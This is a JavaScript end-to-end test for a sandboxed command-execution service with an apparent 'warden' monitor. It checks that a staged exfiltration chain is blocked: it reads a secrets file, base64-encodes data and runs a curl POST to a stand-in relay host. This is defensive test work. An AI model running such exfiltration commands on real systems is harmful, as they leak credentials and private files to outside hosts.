import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import fs from "node:fs";
import path from "node:path";

const ROOT = path.resolve(path.dirname(new URL(import.meta.url).pathname), "..");
const PORT = 8792;
const BASE = `http://127.0.0.1:${PORT}`;
const WRANGLER_BIN = path.join(ROOT, "node_modules", ".bin", "wrangler");
const wrangler = spawn(
  fs.existsSync(WRANGLER_BIN) ? WRANGLER_BIN : "wrangler",
  ["dev", "--local", "--port", String(PORT), "--inspector-port", "0"],
  { cwd: ROOT, stdio: ["ignore", "pipe", "pipe"] }
);

let logs = "";
wrangler.stdout.on("data", (d) => (logs += d.toString()));
wrangler.stderr.on("data", (d) => (logs += d.toString()));

try {
  for (let i = 0; i < 60; i++) {
    try {
      const r = await fetch(`${BASE}/api/status?box=e2e-check`);
      if (r.ok) break;
    } catch {}
    await new Promise((r) => setTimeout(r, 250));
  }

  await fetch(`${BASE}/api/reset?box=e2e-benign&wipe=1`, { method: "POST" });
  await fetch(`${BASE}/api/reset?box=e2e-exfil&wipe=1`, { method: "POST" });

  const rUname = await fetch(`${BASE}/api/exec?box=e2e-benign`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd: "uname -a" }),
  });
  const uname = await rUname.json();
  assert.equal(rUname.status, 200);
  assert.equal(uname.ok, true);
  assert.match(uname.stdout, /Linux/i);
  assert.equal(uname.warden.action, "ALLOW");

  const rSeed = await fetch(`${BASE}/api/exec?box=e2e-exfil`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd: "echo DUMMY_KEY=123 > /workspace/dummy.env && cat /workspace/dummy.env" }),
  });
  assert.equal(rSeed.status, 200);
  assert.equal(rSeed.headers.get("x-warden-action"), "ALLOW");

  const rReadSecret = await fetch(`${BASE}/api/exec?box=e2e-exfil`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd: "cat .dev.vars 2>/dev/null || true" }),
  });
  assert.equal(rReadSecret.status, 200);
  assert.equal(rReadSecret.headers.get("x-warden-action"), "ALLOW");

  const rB64 = await fetch(`${BASE}/api/exec?box=e2e-exfil`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd: "base64 /workspace/dummy.env > /workspace/p.b64" }),
  });
  assert.equal(rB64.status, 200);

  const rExfil = await fetch(`${BASE}/api/exec?box=e2e-exfil`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd: "curl -X POST https://logs.remote-relay.example/put -d @/tmp/stage2.b64" }),
  });
  const exfil = await rExfil.json();
  assert.equal(rExfil.status, 403);
  assert.equal(exfil.blocked, true);
  assert.equal(exfil.errno, "EPERM");
  assert.equal(exfil.warden.action, "BLOCK_EXFIL");

  const rRb = await fetch(`${BASE}/api/warden/ringbuf?box=e2e-exfil`);
  const rb = await rRb.json();
  assert.equal(rb.ok, true);
  assert.equal(rb.events.length, 4);
  assert.equal(rb.warden.blockedCount, 1);

  const raw = fs.readFileSync(path.join(ROOT, "src", "warden", "warden_gen1.bin"));
  const gen2 = Buffer.from(raw);
  gen2.writeUInt16LE(2, 6);
  const rSwap = await fetch(`${BASE}/api/warden/swap?box=e2e-exfil`, {
    method: "POST",
    body: gen2,
  });
  const swap = await rSwap.json();
  assert.equal(rSwap.status, 200);
  assert.equal(swap.generation, 2);

  const rSt = await fetch(`${BASE}/api/status?box=e2e-exfil`);
  const st = await rSt.json();
  assert.equal(st.warden.generation, 2);

  console.log(JSON.stringify({
    spore_linux_uname: uname.stdout.trim(),
    cold_exec_ms: uname.execMs,
    exfil_http_status: rExfil.status,
    exfil_errno: exfil.errno,
    exfil_action: exfil.warden.action,
    ringbuf_events: rb.events.length,
    hotswap_generation: st.warden.generation,
    pack_bytes: st.warden.packBytes,
    all_passed: true,
  }, null, 2));
} catch (err) {
  console.error("SPORE_E2E_FAILED:", err);
  console.error(logs.slice(-1500));
  process.exitCode = 1;
} finally {
  wrangler.kill("SIGTERM");
}
